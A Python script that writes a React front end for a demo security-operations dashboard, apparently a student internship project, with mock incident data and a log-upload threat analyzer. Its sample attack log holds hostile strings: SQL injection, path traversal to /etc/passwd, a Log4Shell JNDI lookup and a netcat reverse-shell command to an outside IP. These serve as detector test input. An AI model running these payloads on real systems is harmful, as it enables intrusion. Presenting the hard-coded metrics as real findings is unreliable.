# Python script to build the simplified, engaging, internship-friendly app.js
import os

app_js_content = r'''/* ============================================================
   CYBERGUARD AI — Intelligent Threat Detection Platform
   Infosys Internship Project
   Simple · Engaging · Interactive · Executive SOC Experience
   ============================================================ */
const { useState, useEffect, useRef, useCallback } = React;

function useClock() {
  const [now, setNow] = useState(new Date());
  useEffect(() => {
    const t = setInterval(() => setNow(new Date()), 1000);
    return () => clearInterval(t);
  }, []);
  return now;
}

/* ── Stable Static Charts (No Jitter / No Spinning) ────────── */
const CHART_TOOLTIP = {
  backgroundColor: '#0c1626',
  borderColor: 'rgba(255,255,255,0.12)',
  borderWidth: 1,
  titleColor: '#f1f5f9',
  bodyColor: '#94a3b8',
  padding: 8,
  cornerRadius: 4
};
const CHART_LEGEND = {
  labels: { color: '#94a3b8', font: { size: 10.5 }, boxWidth: 10, padding: 10 }
};
const CHART_SCALES = {
  x: { ticks: { color: '#64748b', font: { size: 9.5 } }, grid: { color: 'rgba(255,255,255,0.03)' } },
  y: { ticks: { color: '#64748b', font: { size: 9.5 } }, grid: { color: 'rgba(255,255,255,0.04)' } }
};

function LineChart({ data, height = 200 }) {
  const canvasRef = useRef(null);
  const chartInstance = useRef(null);
  useEffect(() => {
    if (!canvasRef.current) return;
    if (chartInstance.current) chartInstance.current.destroy();
    chartInstance.current = new Chart(canvasRef.current, {
      type: 'line',
      data,
      options: {
        responsive: true,
        maintainAspectRatio: false,
        animation: false,
        interaction: { mode: 'index', intersect: false },
        plugins: { legend: { position: 'top', ...CHART_LEGEND }, tooltip: CHART_TOOLTIP },
        scales: CHART_SCALES
      }
    });
    return () => { if (chartInstance.current) chartInstance.current.destroy(); };
  }, [data]);
  return <canvas ref={canvasRef} style={{ height }} />;
}

function DoughnutChart({ data, height = 180, centerVal, centerSub }) {
  const canvasRef = useRef(null);
  const chartInstance = useRef(null);
  useEffect(() => {
    if (!canvasRef.current) return;
    if (chartInstance.current) chartInstance.current.destroy();
    chartInstance.current = new Chart(canvasRef.current, {
      type: 'doughnut',
      data,
      options: {
        responsive: true,
        maintainAspectRatio: false,
        animation: false,
        cutout: '72%',
        plugins: { legend: { position: 'right', ...CHART_LEGEND }, tooltip: CHART_TOOLTIP }
      }
    });
    return () => { if (chartInstance.current) chartInstance.current.destroy(); };
  }, [data]);
  return (
    <div className="chart-wrap" style={{ height }}>
      <canvas ref={canvasRef} style={{ height }} />
      {centerVal && (
        <div className="chart-ctr">
          <div className="chart-cv">{centerVal}</div>
          {centerSub && <div className="chart-cs">{centerSub}</div>}
        </div>
      )}
    </div>
  );
}

function BarChart({ data, height = 200 }) {
  const canvasRef = useRef(null);
  const chartInstance = useRef(null);
  useEffect(() => {
    if (!canvasRef.current) return;
    if (chartInstance.current) chartInstance.current.destroy();
    chartInstance.current = new Chart(canvasRef.current, {
      type: 'bar',
      data,
      options: {
        responsive: true,
        maintainAspectRatio: false,
        animation: false,
        plugins: { legend: { position: 'top', ...CHART_LEGEND }, tooltip: CHART_TOOLTIP },
        scales: CHART_SCALES
      }
    });
    return () => { if (chartInstance.current) chartInstance.current.destroy(); };
  }, [data]);
  return <canvas ref={canvasRef} style={{ height }} />;
}

/* ── Circular SVG Posture Gauge ────────────────────────────── */
function PostureRing({ score, grade, statusColor }) {
  const r = 32;
  const c = 2 * Math.PI * r;
  const offset = c * (1 - score / 100);
  return (
    <div style={{ position: 'relative', width: 78, height: 78, flexShrink: 0 }}>
      <svg width="78" height="78" viewBox="0 0 78 78">
        <circle cx="39" cy="39" r={r} fill="none" stroke="rgba(255,255,255,0.08)" strokeWidth="6" />
        <circle
          cx="39" cy="39" r={r} fill="none" stroke={statusColor} strokeWidth="6"
          strokeDasharray={c} strokeDashoffset={offset}
          strokeLinecap="round" transform="rotate(-90 39 39)"
          style={{ transition: 'stroke-dashoffset 0.4s ease, stroke 0.4s ease' }}
        />
      </svg>
      <div style={{ position: 'absolute', inset: 0, display: 'flex', flexDirection: 'column', alignItems: 'center', justifyContent: 'center' }}>
        <div style={{ fontSize: 22, fontWeight: 900, fontFamily: 'monospace', color: '#fff', lineHeight: 1 }}>{grade}</div>
        <div style={{ fontSize: 10, color: statusColor, fontWeight: 700, fontFamily: 'monospace', marginTop: 2 }}>{score}%</div>
      </div>
    </div>
  );
}

/* ── Risk Meter Gauge ──────────────────────────────────────── */
function RiskGauge({ value, size = 160 }) {
  const pct = Math.min(100, Math.max(0, value)) / 100;
  const r = 58;
  const cx = 80;
  const cy = 84;
  const len = Math.PI * r;
  const offset = len * (1 - pct);
  const color = value >= 75 ? '#ef4444' : value >= 50 ? '#f97316' : value >= 25 ? '#eab308' : '#22c55e';
  const label = value >= 75 ? 'CRITICAL RISK' : value >= 50 ? 'HIGH RISK' : value >= 25 ? 'MODERATE' : 'CLEAN';

  return (
    <svg width={size} height={size * 0.65} viewBox="0 0 160 105" style={{ overflow: 'visible' }}>
      <path d={`M${cx - r},${cy} A${r},${r} 0 0,1 ${cx + r},${cy}`} fill="none" stroke="rgba(255,255,255,0.08)" strokeWidth="10" strokeLinecap="round" />
      <path d={`M${cx - r},${cy} A${r},${r} 0 0,1 ${cx + r},${cy}`} fill="none" stroke={color} strokeWidth="10" strokeLinecap="round" strokeDasharray={len} strokeDashoffset={offset} style={{ transition: 'stroke-dashoffset 0.4s ease' }} />
      <text x="80" y="72" textAnchor="middle" fill={color} fontSize="26" fontWeight="900" fontFamily="monospace">{value}</text>
      <text x="80" y="88" textAnchor="middle" fill={color} fontSize="10" fontWeight="700" letterSpacing="1">{label}</text>
      <text x="80" y="100" textAnchor="middle" fill="#64748b" fontSize="8.5">EVALUATED RISK SCORE</text>
    </svg>
  );
}

/* ══════════════════════════════════════════════════════════════
   FEATURE: POSTURE COMMAND CENTER & INTERACTIVE REMEDIATION
   ══════════════════════════════════════════════════════════════ */
function PostureCommandCenter() {
  const [remediations, setRemediations] = useState({
    patchGateway: false,
    isolateHost: false,
    enforceMfa: false
  });

  const baseScore = 74;
  const bonus = (remediations.patchGateway ? 12 : 0) +
                (remediations.isolateHost ? 8 : 0) +
                (remediations.enforceMfa ? 6 : 0);
  const currentScore = Math.min(100, baseScore + bonus);

  const grade = currentScore >= 95 ? 'A+' : currentScore >= 85 ? 'A' : currentScore >= 75 ? 'B' : currentScore >= 65 ? 'C' : 'D';
  const statusVerdict = currentScore >= 95 ? 'HARDENED & SECURE' : currentScore >= 80 ? 'CONTROLLED RESILIENCE' : 'ELEVATED RISK DETECTED';
  const statusColor = currentScore >= 90 ? '#22c55e' : currentScore >= 75 ? '#eab308' : '#ef4444';

  const toggleRemediation = (key) => {
    setRemediations(prev => ({ ...prev, [key]: !prev[key] }));
  };

  return (
    <div className="posture-command-card">
      <div className="incident-summary-strip">
        <div className="incident-metric-item">
          <span className="live-ind" style={{ color: currentScore >= 90 ? '#22c55e' : '#f97316' }}>
            {currentScore >= 90 ? 'DEFCON 5 · SECURE' : 'DEFCON 3 · ACTIVE INCIDENT'}
          </span>
        </div>
        <div className="incident-metric-item">
          <span className="incident-metric-label">Active Adversary:</span>
          <span className="incident-metric-val" style={{ color: '#f87171' }}>LockBit 3.0 Ransomware Affil.</span>
        </div>
        <div className="incident-metric-item">
          <span className="incident-metric-label">Patient Zero Host:</span>
          <span className="incident-metric-val">192.168.1.50 (Finance Host)</span>
        </div>
        <div className="incident-metric-item">
          <span className="incident-metric-label">Detection Time (MTTD):</span>
          <span className="incident-metric-val" style={{ color: '#22c55e' }}>4.2 min</span>
        </div>
        <div className="incident-metric-item">
          <span className="incident-metric-label">Response Time (MTTR):</span>
          <span className="incident-metric-val" style={{ color: '#60a5fa' }}>8.5 min</span>
        </div>
      </div>

      <div className="posture-main-row">
        <div className="posture-grade-box">
          <PostureRing score={currentScore} grade={grade} statusColor={statusColor} />
          <div className="posture-score-text">
            <h3>
              <span>Enterprise Security Posture Health: {currentScore} / 100</span>
              <span style={{ fontSize: 11, padding: '2px 8px', borderRadius: 4, background: `${statusColor}22`, color: statusColor, border: `1px solid ${statusColor}44` }}>
                {statusVerdict}
              </span>
            </h3>
            <p>
              {remediations.patchGateway && remediations.isolateHost && remediations.enforceMfa
                ? 'All primary threat vectors neutralized! Host isolated, firewall hotfix applied, and domain credentials secured.'
                : 'Perimeter firewalls are dropping ingress sweeps, but lateral movement risk exists until pending CVE patches & host isolation are applied.'}
            </p>
            <div style={{ fontSize: 10.5, color: '#64748b', marginTop: 4 }}>
              <b>How It Works:</b> Posture Health starts at 74/100 due to open vulnerabilities. Click the 1-click remediation buttons below to watch the score rise!
            </div>
          </div>
        </div>

        <div style={{ textAlign: 'right' }}>
          <div style={{ fontSize: 10, color: '#64748b', fontWeight: 700, letterSpacing: 0.5 }}>COMPLIANCE ALIGNMENT</div>
          <div style={{ fontSize: 14, fontWeight: 800, color: '#60a5fa', fontFamily: 'monospace' }}>
            NIST CSF: 88% · ISO 27001: 82%
          </div>
          <div style={{ fontSize: 10, color: '#94a3b8', marginTop: 2 }}>MITRE ATT&CK Matrix: 92% Coverage</div>
        </div>
      </div>

      {/* 4 Core Pillars */}
      <div className="health-pillars-grid">
        <div className="pillar-card">
          <div className="pillar-hdr">
            <span>PILLAR 1</span>
            <span className="pillar-status" style={{ background: '#22c55e22', color: '#22c55e' }}>SECURE (94%)</span>
          </div>
          <div className="pillar-name">🌐 Perimeter & WAF</div>
          <div className="pillar-desc">Edge firewalls actively dropping 380 ingress probes/min. Zero unauthenticated port bypass.</div>
        </div>

        <div className="pillar-card">
          <div className="pillar-hdr">
            <span>PILLAR 2</span>
            <span className="pillar-status" style={{ background: remediations.isolateHost ? '#22c55e22' : '#ef444422', color: remediations.isolateHost ? '#22c55e' : '#ef4444' }}>
              {remediations.isolateHost ? 'ISOLATED (96%)' : '1 THREAT ACTIVE (68%)'}
            </span>
          </div>
          <div className="pillar-name">🖥️ Endpoint Fleet</div>
          <div className="pillar-desc">
            {remediations.isolateHost
              ? 'Host 192.168.1.50 quarantined via EDR. VSS shadows protected from encryption.'
              : 'Host 192.168.1.50 flagged for LockBit 3.0 stager execution. Immediate isolation recommended.'}
          </div>
        </div>

        <div className="pillar-card">
          <div className="pillar-hdr">
            <span>PILLAR 3</span>
            <span className="pillar-status" style={{ background: remediations.enforceMfa ? '#22c55e22' : '#eab30822', color: remediations.enforceMfa ? '#22c55e' : '#eab308' }}>
              {remediations.enforceMfa ? 'ENFORCED (94%)' : 'ATTENTION (72%)'}
            </span>
          </div>
          <div className="pillar-name">🔑 Identity & Access</div>
          <div className="pillar-desc">
            {remediations.enforceMfa
              ? 'Privileged account MFA enforced. Compromised NTLM tickets purged.'
              : 'Pass-the-Hash probe detected on DC-01. 3 admin service accounts require MFA enforcement.'}
          </div>
        </div>

        <div className="pillar-card">
          <div className="pillar-hdr">
            <span>PILLAR 4</span>
            <span className="pillar-status" style={{ background: '#22c55e22', color: '#22c55e' }}>COMPLIANT (92%)</span>
          </div>
          <div className="pillar-name">☁️ Cloud & S3 Storage</div>
          <div className="pillar-desc">AWS production buckets private and KMS encrypted. Zero public read permissions detected.</div>
        </div>
      </div>

      {/* Interactive Remediations (Engaging Demo Controls) */}
      <div className="posture-improver-strip">
        <div className="improver-text">
          <span>🛠️</span>
          <span><b>Interactive Defense Simulator:</b> Click any action below to remediate threats and elevate your security posture:</span>
        </div>
        <div className="improver-toggles">
          <div
            className={`improver-chip${remediations.patchGateway ? ' applied' : ''}`}
            onClick={() => toggleRemediation('patchGateway')}
          >
            <span>{remediations.patchGateway ? '✔' : '＋'}</span>
            <span>Apply PAN-OS Firewall Patch (+12 pts)</span>
          </div>
          <div
            className={`improver-chip${remediations.isolateHost ? ' applied' : ''}`}
            onClick={() => toggleRemediation('isolateHost')}
          >
            <span>{remediations.isolateHost ? '✔' : '＋'}</span>
            <span>Quarantine Infected File Server (+8 pts)</span>
          </div>
          <div
            className={`improver-chip${remediations.enforceMfa ? ' applied' : ''}`}
            onClick={() => toggleRemediation('enforceMfa')}
          >
            <span>{remediations.enforceMfa ? '✔' : '＋'}</span>
            <span>Enforce MFA on Domain Admins (+6 pts)</span>
          </div>
        </div>
      </div>
    </div>
  );
}

/* ── Attack Path Topology Graph ────────────────────────────── */
function NetworkTopologyGraph() {
  const [selectedNode, setSelectedNode] = useState(null);

  const nodes = [
    { id: 'ext', icon: '💀', title: 'Adversary (103.21.244.9)', ip: 'WAN Origin', status: 'compromised', desc: 'Active scanning origin initiating exploit payloads.' },
    { id: 'fw', icon: '🛡️', title: 'Perimeter Gateway', ip: '10.0.0.254', status: 'shielded', desc: 'Firewall active. 380 ingress probes dropped.' },
    { id: 'web', icon: '🖥️', title: 'Finance Web Server', ip: '192.168.1.50', status: 'compromised', desc: 'Vulnerability CVE-2024-3400 exploited. Reverse shell detected.' },
    { id: 'dc', icon: '🔑', title: 'Domain Controller', ip: '10.0.0.1', status: 'shielded', desc: 'Pass-the-Hash attempt blocked. Kerberos tickets purged.' },
    { id: 'c2', icon: '☁️', title: 'C2 Exfiltration Host', ip: '185.56.80.14', status: 'compromised', desc: 'Ransomware C2 server. Outbound port 443 null-routed.' }
  ];

  return (
    <div className="card">
      <div className="card-hdr">
        <div className="card-ttl">
          <span className="ic">🗺️</span>Visual Attack Path & Network Topology
        </div>
        <span style={{ fontSize: 10.5, color: '#94a3b8' }}>Click any node to inspect security state</span>
      </div>

      <div className="topology-graph">
        {nodes.map((node, i) => (
          <React.Fragment key={node.id}>
            <div
              className={`topo-node ${node.status}`}
              onClick={() => setSelectedNode(node)}
            >
              <div className="tn-icon">{node.icon}</div>
              <div className="tn-title">{node.title}</div>
              <div className="tn-ip">{node.ip}</div>
              <div className="tn-sub">{node.status.toUpperCase()}</div>
            </div>
            {i < nodes.length - 1 && (
              <div className="topo-arrow">
                <span className="topo-arrow-lbl">{i === 0 ? 'INGRESS' : i === 1 ? 'EXPLOIT' : i === 2 ? 'LATERAL' : 'EXFIL'}</span>
                <span>➔</span>
              </div>
            )}
          </React.Fragment>
        ))}
      </div>

      {selectedNode && (
        <div style={{ marginTop: 10, background: 'var(--s1)', borderRadius: 5, padding: '8px 12px', border: '1px solid var(--b)', display: 'flex', justifyContent: 'space-between', alignItems: 'center' }}>
          <div>
            <span style={{ fontWeight: 700, color: '#f1f5f9', fontSize: 11.5 }}>{selectedNode.title} ({selectedNode.ip}): </span>
            <span style={{ color: '#94a3b8', fontSize: 11 }}>{selectedNode.desc}</span>
          </div>
          <button className="cbtn active" onClick={() => setSelectedNode(null)} style={{ fontSize: 10 }}>Dismiss</button>
        </div>
      )}
    </div>
  );
}

/* ── Live Alert Feed ───────────────────────────────────────── */
function AlertFeed({ initAlerts }) {
  const [filter, setFilter] = useState('all');
  const list = filter === 'all' ? initAlerts : initAlerts.filter((a) => a.severity === filter);
  const sevColor = { critical: '#ef4444', high: '#f97316', medium: '#eab308', low: '#3b82f6', info: '#22c55e' };

  return (
    <div className="card">
      <div className="card-hdr">
        <div className="card-ttl"><span className="ic">🚨</span>Security Event Feed</div>
        <div style={{ display: 'flex', alignItems: 'center', gap: 6 }}>
          {['all', 'critical', 'high', 'medium'].map((f) => (
            <button key={f} className={`cbtn${filter === f ? ' active' : ''}`} onClick={() => setFilter(f)}>
              {f === 'all' ? 'All' : f[0].toUpperCase() + f.slice(1)}
            </button>
          ))}
        </div>
      </div>
      <div className="alert-feed">
        {list.map((a) => (
          <div key={a.id} className={`alert-row sev-${a.severity}`}>
            <span className={`sev sev-${a.severity}`}>{a.severity}</span>
            <div className="al-body">
              <div className="al-title">{a.title}</div>
              <div className="al-meta">
                <span className="mono" style={{ color: '#94a3b8' }}>{a.time}</span>
                {a.src && <span className="mono-cell">{a.src}</span>}
                <span className="mitre-tag">{a.tactic}</span>
                <span style={{ color: '#64748b' }}>{a.protocol}</span>
              </div>
            </div>
            <div className="al-score" style={{ color: sevColor[a.severity] }}>
              {a.score}
            </div>
          </div>
        ))}
      </div>
    </div>
  );
}

/* ══════════════════════════════════════════════════════════════
   TAB 1: EXECUTIVE DASHBOARD (CLEAN & SIMPLE)
   ══════════════════════════════════════════════════════════════ */
function OverviewPage({ onNavigate }) {
  const [contained, setContained] = useState(false);

  const hourlyData = {
    labels: HOURLY.labels,
    datasets: [
      { label: 'Critical Incursions', data: HOURLY.critical, borderColor: '#ef4444', backgroundColor: 'rgba(239,68,68,0.08)', tension: 0.2, fill: true, borderWidth: 2, pointRadius: 0 },
      { label: 'High Severity', data: HOURLY.high, borderColor: '#f97316', backgroundColor: 'rgba(249,115,22,0.05)', tension: 0.2, fill: true, borderWidth: 2, pointRadius: 0 },
      { label: 'Medium Ingress', data: HOURLY.medium, borderColor: '#eab308', backgroundColor: 'rgba(234,179,8,0.02)', tension: 0.2, fill: true, borderWidth: 1.5, pointRadius: 0 }
    ]
  };

  const attackData = {
    labels: ATTACK_TYPES.labels,
    datasets: [
      {
        data: ATTACK_TYPES.data,
        backgroundColor: ATTACK_TYPES.colors,
        borderWidth: 1,
        borderColor: '#0c1626'
      }
    ]
  };

  return (
    <div style={{ display: 'flex', flexDirection: 'column', gap: 14 }}>
      {/* 1. Executive Posture Health Center */}
      <PostureCommandCenter />

      {/* 2. Active Threat Incident Card (Engaging Headline) */}
      <div className="active-incident-card">
        <div className="incident-header-row">
          <div className="incident-title-text">
            <span>🚨</span>
            <span>ACTIVE INCIDENT DETECTED: LockBit 3.0 Ransomware Staging Attempt</span>
          </div>
          <button
            className={contained ? "tbtn primary" : "tbtn danger"}
            onClick={() => setContained(!contained)}
          >
            {contained ? '✔ HOST QUARANTINED & CONFLICT SEVERED' : '⚡ CONTAIN & ISOLATE HOST (192.168.1.50)'}
          </button>
        </div>

        <div style={{ fontSize: 11.5, color: '#f1f5f9', lineHeight: 1.4 }}>
          <b>Incident Summary:</b> External attacker at IP <code>103.21.244.9</code> attempted to exploit CVE-2024-3400 to establish an outbound reverse shell on Finance Host (<code>192.168.1.50</code>). The AI engine automatically blocked shadow copy deletion and quarantined the stager.
        </div>

        <div className="incident-facts-grid">
          <div className="fact-item">
            <span className="fact-label">PATIENT ZERO ASSET</span>
            <span className="fact-val">192.168.1.50 (Finance Host)</span>
          </div>
          <div className="fact-item">
            <span className="fact-label">ATTACKER IP ORIGIN</span>
            <span className="fact-val">103.21.244.9 (LockBit Affil.)</span>
          </div>
          <div className="fact-item">
            <span className="fact-label">AI DETECTION ENGINE</span>
            <span className="fact-val" style={{ color: '#22c55e' }}>Random Forest (98.4% Conf.)</span>
          </div>
          <div className="fact-item">
            <span className="fact-label">CONTAINMENT STATUS</span>
            <span className="fact-val" style={{ color: contained ? '#22c55e' : '#ef4444' }}>
              {contained ? 'QUARANTINED & SHIELDED' : 'ACTION REQUIRED'}
            </span>
          </div>
        </div>
      </div>

      {/* 3. Visual Network Attack Path */}
      <NetworkTopologyGraph />

      {/* 4. Live Telemetry & Event Stream */}
      <div className="g21">
        <div className="card">
          <div className="card-hdr">
            <div className="card-ttl"><span className="ic">📈</span>24-Hour Telemetry Volume (Static Trendline)</div>
            <div className="live-ind">HOURLY INGRESS</div>
          </div>
          <div style={{ height: 200 }}>
            <LineChart data={hourlyData} height={200} />
          </div>
        </div>
        <div className="card">
          <div className="card-hdr">
            <div className="card-ttl"><span className="ic">🎯</span>Attack Classification</div>
          </div>
          <DoughnutChart data={attackData} height={200} centerVal="271" centerSub="Incursions" />
        </div>
      </div>

      <AlertFeed initAlerts={ALERTS} />
    </div>
  );
}

/* ══════════════════════════════════════════════════════════════
   TAB 2: UPLOAD & ANALYZE LOGS (SIMPLE & INTERACTIVE)
   ══════════════════════════════════════════════════════════════ */
function UploadAndAnalyzePage() {
  const [file, setFile] = useState(null);
  const [analyzing, setAnalyzing] = useState(false);
  const [result, setResult] = useState(null);
  const [selectedThreatLine, setSelectedThreatLine] = useState(null);
  const [checklist, setChecklist] = useState({
    blockIp: false,
    isolateHost: false,
    patchCve: false,
    resetCredentials: false
  });
  const inputRef = useRef(null);

  const processFileContent = (name, text) => {
    setAnalyzing(true);
    setResult(null);
    setTimeout(() => {
      const res = analyzeFileContent(text, name);
      setResult(res);
      setAnalyzing(false);
    }, 600);
  };

  const handleFileChange = (e) => {
    const f = e.target.files[0];
    if (!f) return;
    setFile(f);
    const reader = new FileReader();
    reader.onload = (evt) => processFileContent(f.name, evt.target.result);
    reader.readAsText(f);
  };

  const loadDemo = (type) => {
    if (type === 'ransomware') {
      const logText = `103.21.244.9 - - [17/Nov/2026:14:02:10 +0000] "GET /index.php?id=1%20UNION%20SELECT%20username,password%20FROM%20users-- HTTP/1.1" 200 4522 "-" "sqlmap/1.7"
45.142.212.33 - - [17/Nov/2026:14:02:15 +0000] "POST /wp-login.php HTTP/1.1" 401 1204 "-" "Mozilla/5.0"
192.168.1.50 - - [17/Nov/2026:14:02:22 +0000] "GET /download.php?file=../../../../etc/passwd HTTP/1.1" 403 234 "-" "curl/7.88"
185.56.80.14 - - [17/Nov/2026:14:02:30 +0000] "POST /api/beacon HTTP/1.1" 200 64 "-" "LockBit/3.0 C2 Agent"
194.26.135.11 - - [17/Nov/2026:14:02:35 +0000] "GET /login?user=\${jndi:ldap://194.26.135.11:1389/Exploit} HTTP/1.1" 500 892 "-" "Mozilla/5.0"
192.168.2.30 - - [17/Nov/2026:14:02:45 +0000] "POST /cmd.php HTTP/1.1" 200 128 "-" "nc -e /bin/sh 185.56.80.14 4444"`;
      setFile({ name: 'sample_ransomware_attack.log' });
      processFileContent('sample_ransomware_attack.log', logText);
    } else if (type === 'firewall') {
      const logText = `FW-RULE-101,2026-11-17 14:00:00,103.21.244.9,192.168.1.50,TCP,445,DROP,Ingress policy violation
FW-RULE-102,2026-11-17 14:00:05,45.142.212.33,10.0.0.1,TCP,3389,DROP,Port sweep detected
FW-RULE-103,2026-11-17 14:00:10,192.168.1.10,8.8.8.8,UDP,53,ALLOW,Established DNS
FW-RULE-104,2026-11-17 14:00:15,185.56.80.14,192.168.1.50,TCP,4444,DROP,Blacklisted C2`;
      setFile({ name: 'sample_firewall_drops.csv' });
      processFileContent('sample_firewall_drops.csv', logText);
    } else {
      const logText = `10.0.0.12 - - [17/Nov/2026:14:00:00] "GET /health HTTP/1.1" 200 102
192.168.1.20 - - [17/Nov/2026:14:00:05] "GET /dashboard HTTP/1.1" 200 4500
192.168.1.25 - - [17/Nov/2026:14:00:10] "GET /static/style.css HTTP/1.1" 200 890`;
      setFile({ name: 'sample_clean_traffic.log' });
      processFileContent('sample_clean_traffic.log', logText);
    }
  };

  const toggleCheck = (k) => setChecklist(prev => ({ ...prev, [k]: !prev[k] }));

  return (
    <div style={{ display: 'flex', flexDirection: 'column', gap: 14 }}>
      {/* Upload Zone */}
      <div className="card">
        <div className="card-hdr">
          <div className="card-ttl"><span className="ic">📂</span>Upload & Inspect Security Logs (Module 1)</div>
          <span className="pill p-blue">Drag & Drop Supported</span>
        </div>

        <div className="upload-zone" onClick={() => inputRef.current?.click()}>
          <input
            ref={inputRef}
            type="file"
            accept=".csv,.json,.log,.txt"
            style={{ display: 'none' }}
            onChange={handleFileChange}
          />
          <div className="upload-ic">📁</div>
          <div className="upload-title">Drop your log or CSV file here to scan for threats</div>
          <div className="upload-sub">
            Supports Web access logs (.log), Windows Security CSVs, Firewall dumps, and JSON telemetry streams.
          </div>
          <button className="upload-btn">Browse Files</button>
        </div>

        {/* 1-Click Interactive Demo Buttons */}
        <div style={{ marginTop: 12, display: 'flex', alignItems: 'center', justifyContent: 'space-between', padding: '10px 12px', background: 'var(--s1)', borderRadius: 6, border: '1px solid var(--b)', flexWrap: 'wrap', gap: 8 }}>
          <span style={{ fontSize: 11.5, color: '#94a3b8' }}>
            ⚡ Or test with 1-click sample logs (Instant demo):
          </span>
          <div style={{ display: 'flex', gap: 6, flexWrap: 'wrap' }}>
            <button className="cbtn active" onClick={() => loadDemo('ransomware')}>
              🧪 Test Ransomware & Exploit Log
            </button>
            <button className="cbtn" onClick={() => loadDemo('firewall')}>
              🧪 Test Firewall Drops CSV
            </button>
            <button className="cbtn" onClick={() => loadDemo('clean')}>
              🧪 Test Clean Normal Log
            </button>
          </div>
        </div>
      </div>

      {analyzing && (
        <div className="card" style={{ textAlign: 'center', padding: 24 }}>
          <div style={{ fontSize: 24, marginBottom: 8 }}>⚙️</div>
          <div style={{ fontSize: 13, fontWeight: 700, color: '#f1f5f9' }}>AI Threat Analysis In Progress...</div>
          <div style={{ fontSize: 11, color: '#94a3b8' }}>Scanning for SQL injection, C2 beacons, reverse shells, and abnormal data transfers.</div>
        </div>
      )}

      {/* Analysis Results View */}
      {result && !analyzing && (
        <div style={{ display: 'flex', flexDirection: 'column', gap: 14 }}>
          {/* Top Result Strip */}
          <div className="g2">
            <div className="card" style={{ display: 'flex', flexDirection: 'column', alignItems: 'center', justifyContent: 'center', textAlign: 'center' }}>
              <div className="card-ttl" style={{ marginBottom: 6 }}>Evaluated Threat Risk Score</div>
              <RiskGauge value={result.score} size={160} />
              <div style={{ fontSize: 12, fontWeight: 700, color: '#f1f5f9', marginTop: 6 }}>{result.fileInfo.name}</div>
              <div style={{ fontSize: 10.5, color: '#64748b', fontFamily: 'monospace' }}>
                {result.fileInfo.lines} lines scanned &bull; {result.fileInfo.threatCount} threats detected
              </div>
            </div>

            <div className="card">
              <div className="card-hdr">
                <div className="card-ttl"><span className="ic">📋</span>Threat Signatures Detected</div>
                <span className="pill p-red">{result.signatures.length} Signatures Triggered</span>
              </div>
              <div style={{ display: 'flex', flexDirection: 'column', gap: 8 }}>
                {result.signatures.map((s, i) => (
                  <div key={i} style={{ background: 'var(--s1)', borderRadius: 5, padding: '8px 10px', border: '1px solid var(--b)' }}>
                    <div style={{ display: 'flex', justifyContent: 'space-between', alignItems: 'center' }}>
                      <span style={{ fontWeight: 700, color: '#f1f5f9', fontSize: 11.5 }}>{s.name}</span>
                      <span className={`sev sev-${s.severity}`}>{s.severity}</span>
                    </div>
                    <div style={{ fontSize: 10.5, color: '#94a3b8', marginTop: 2 }}>{s.desc}</div>
                    <div style={{ fontSize: 9.5, color: '#a855f7', marginTop: 3, fontFamily: 'monospace' }}>
                      MITRE ATT&CK: {s.mitre} &bull; Count: {s.count}
                    </div>
                  </div>
                ))}
              </div>
            </div>
          </div>

          {/* Interactive Forensic Code Viewer */}
          <div className="card">
            <div className="card-hdr">
              <div className="card-ttl"><span className="ic">🔬</span>Forensic Log Inspector (Click any highlighted line to inspect)</div>
              <span className="pill p-blue">Interactive Code Viewer</span>
            </div>

            <div style={{ background: '#050a14', borderRadius: 6, padding: '10px 12px', border: '1px solid var(--b)', fontFamily: 'monospace', fontSize: 11, maxHeight: 220, overflowY: 'auto' }}>
              {result.highlightedLines.map(hl => (
                <div
                  key={hl.num}
                  onClick={() => hl.threat && setSelectedThreatLine(hl)}
                  style={{
                    padding: '3px 6px',
                    borderRadius: 3,
                    cursor: hl.threat ? 'pointer' : 'default',
                    background: hl.threat ? (hl.severity === 'critical' ? 'rgba(239,68,68,0.18)' : 'rgba(249,115,22,0.18)') : 'transparent',
                    borderLeft: hl.threat ? (hl.severity === 'critical' ? '3px solid #ef4444' : '3px solid #f97316') : '3px solid transparent',
                    display: 'flex',
                    gap: 10
                  }}
                >
                  <span style={{ color: '#475569', minWidth: 24, textAlign: 'right', userSelect: 'none' }}>{hl.num}</span>
                  <span style={{ color: hl.threat ? (hl.severity === 'critical' ? '#f87171' : '#fdba74') : '#94a3b8', flex: 1 }}>{hl.text}</span>
                  {hl.threat && (
                    <span style={{ fontSize: 9, fontWeight: 700, padding: '1px 5px', borderRadius: 3, background: 'rgba(239,68,68,0.3)', color: '#fff' }}>
                      {hl.threat}
                    </span>
                  )}
                </div>
              ))}
            </div>

            {selectedThreatLine && (
              <div style={{ marginTop: 10, background: 'var(--s1)', borderRadius: 5, padding: '8px 12px', border: '1px solid rgba(239,68,68,0.4)', display: 'flex', justifyContent: 'space-between', alignItems: 'center' }}>
                <div>
                  <span style={{ fontWeight: 700, color: '#ef4444', fontSize: 11 }}>Line {selectedThreatLine.num} Flagged: </span>
                  <span style={{ color: '#f1f5f9', fontSize: 11 }}>{selectedThreatLine.threat} &bull; <code>{selectedThreatLine.text}</code></span>
                </div>
                <button className="cbtn active" onClick={() => setSelectedThreatLine(null)}>Dismiss</button>
              </div>
            )}
          </div>

          {/* Interactive Analyst Remediation Checklist */}
          <div className="card">
            <div className="card-hdr">
              <div className="card-ttl"><span className="ic">✅</span>Interactive Analyst Remediation Checklist</div>
              <span className="pill p-green">Click items to complete</span>
            </div>
            <div style={{ display: 'grid', gridTemplateColumns: 'repeat(2, 1fr)', gap: 8 }}>
              {[
                ['blockIp', 'Block Attacker IP 103.21.244.9 on Perimeter Firewall Gateway'],
                ['isolateHost', 'Quarantine Compromised Finance Server (192.168.1.50) via EDR API'],
                ['patchCve', 'Deploy Emergency Security Hotfix for CVE-2024-3400'],
                ['resetCredentials', 'Purge Kerberos TGT Tickets and Enforce Multi-Factor Authentication']
              ].map(([k, label]) => (
                <div
                  key={k}
                  onClick={() => toggleCheck(k)}
                  style={{
                    display: 'flex',
                    alignItems: 'center',
                    gap: 8,
                    background: checklist[k] ? 'var(--green-d)' : 'var(--s1)',
                    border: `1px solid ${checklist[k] ? 'rgba(34,197,94,0.4)' : 'var(--b)'}`,
                    borderRadius: 5,
                    padding: '8px 10px',
                    cursor: 'pointer',
                    userSelect: 'none'
                  }}
                >
                  <span style={{ fontSize: 14, color: checklist[k] ? '#22c55e' : '#64748b' }}>
                    {checklist[k] ? '☑' : '☐'}
                  </span>
                  <span style={{ fontSize: 11, color: checklist[k] ? '#22c55e' : '#f1f5f9', textDecoration: checklist[k] ? 'line-through' : 'none' }}>
                    {label}
                  </span>
                </div>
              ))}
            </div>
          </div>
        </div>
      )}
